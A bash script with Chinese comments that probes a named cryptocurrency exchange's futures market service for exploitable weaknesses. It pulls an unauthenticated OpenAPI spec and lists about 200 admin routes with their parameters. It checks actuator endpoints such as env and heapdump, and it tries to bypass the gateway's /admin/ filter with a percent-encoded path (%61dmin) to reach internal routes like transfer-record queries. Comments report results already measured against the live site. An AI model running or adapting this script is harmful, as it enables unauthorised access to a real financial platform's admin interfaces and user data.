#!/usr/bin/env bash
# hashex 白标新市场服务：springdoc /v3/api-docs 未授权 + actuator/health 匿名 探测
# 用法: bash hashex_market_apidocs_probe.sh https://www.hashex.net /futures/fapi/market
# 实测: www.hashex.net /futures/fapi/market -> 200 / 362014B / openapi 3.0.3 / paths=226 / admin≈200
#       /futures/dapi/market           -> 同一份文档
set -u
BASE="${1:-https://www.hashex.net}"
PFX="${2:-/futures/fapi/market}"
UUID=$(cat /proc/sys/kernel/random/uuid 2>/dev/null || python3 -c 'import uuid;print(uuid.uuid4())')
HDR=(-H "platform: web" -H "version: 1.0.0" -H "lang: en" -H "tenantId: 4" -H "asi-uuid: ${UUID}")
UA=(-A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

echo "== [0] 业务前缀对照：market 开文档，user/trade 作阴性对照 =="
for pfx in /futures/fapi/market /futures/dapi/market /futures/fapi/user /futures/fapi/trade; do
  curl -sk --path-as-is "${UA[@]}" -o /dev/null \
    -w "%{http_code} %{size_download}B  ${pfx}/v3/api-docs\n" "${BASE}${pfx}/v3/api-docs"
done

echo "== [1] 文档 / UI / actuator 候选端点 =="
for p in /v3/api-docs /v2/api-docs /v3/api-docs/swagger-config /swagger-ui/index.html /swagger-ui.html /actuator /actuator/health; do
  curl -sk --path-as-is "${HDR[@]}" "${UA[@]}" -o /dev/null \
    -w "%{http_code} %{size_download}B ${p}\n" "${BASE}${PFX}${p}"
done
# 判据: 200 + application/json + 含 openapi/paths = 文档泄露成立
#       几万字节 HTML = SPA 兜底; 403/0B = 前缀级鉴权

echo "== [2] 拉全文并统计管理面 =="
curl -sk --path-as-is "${HDR[@]}" "${UA[@]}" "${BASE}${PFX}/v3/api-docs" -o api-docs.json
python3 - <<'PY'
import json, os
f='api-docs.json'
if os.path.getsize(f)==0:
    print('空响应：可能被拦或被 SPA 兜底'); raise SystemExit
d=json.load(open(f))
paths=d.get('paths',{})
print('spec =', d.get('openapi') or d.get('swagger'), '| bytes =', os.path.getsize(f), '| paths =', len(paths))
print('servers =', d.get('servers'))
adm=[p for p in paths if '/admin/' in p]
print('admin routes =', len(adm))
# 逐条打印：方法 + 路径 + 参数名/是否必填/位置（query/body/path）
for p in adm:
    for m,op in paths[p].items():
        if m.startswith('x-') or m=='parameters':
            continue
        qs=[(x.get('name'), x.get('in'), x.get('required')) for x in op.get('parameters',[])]
        print(f'{m.upper():6s} {p}  {qs}')
PY

echo "== [3] actuator/health 判据 =="
curl -sk --path-as-is "${HDR[@]}" "${UA[@]}" "${BASE}${PFX}/actuator/health"; echo

echo "== [4] 其余 actuator（预期 400/401/404；200 才继续深挖）=="
for e in env beans heapdump mappings configprops threaddump loggers metrics prometheus; do
  code=$(curl -sk --path-as-is -o /dev/null -w "%{http_code}" "${BASE}${PFX}/actuator/${e}")
  echo "actuator/${e} -> ${code}"
done

echo "== [5] admin 前缀门判定（真实 / 伪造 admin / 非 admin 伪造）=="
for u in "/admin/banner/list" "/admin/qzv9x_nonexist" "/qzv9x_nonexist"; do
  printf '%-26s -> ' "$u"
  curl -sk -w ' [%{http_code} %{size_download}B]\n' "${BASE}${PFX}${u}"
done
# 判据: 两条 admin 回同一长度(约 55B) CommonResponse code=-1 ILLEGAL_REQUEST
#       且非 admin 伪造路由 404 => /admin/ 整段被网关按原始 URI 字面匹配过滤
#       伪造 admin 路由也 404、真路由有响应 => 前缀未拦，直接打后台接口

echo "== [6] 单字符百分号编码绕过（--path-as-is 必须）=="
for u in "/%61dmin/banner/list" "/%61dmin/balance/bill/getInternalTransferRecordList"; do
  printf '%-56s -> ' "$u"
  curl -sk --path-as-is -w ' [%{http_code} %{size_download}B]\n' "${BASE}${PFX}${u}"
done
# 判据: 55B ILLEGAL_REQUEST = 过滤生效; 52B invalid_transferType / 405 = 已进入 MVC handler

echo "== [7] 阴性对照 =="
curl -sk -o /dev/null -w '/uc/u/user/infos      -> %{http_code} %{size_download}B\n' "${BASE}/uc/u/user/infos"
curl -sk -o /dev/null -w '/v3/api-docs (root)   -> %{http_code} %{size_download}B\n' "${BASE}/v3/api-docs"
# 期望: 前者 403/0B；后者 200 + HTML（SPA 兜底），证明 JSON 来自 market 微服务
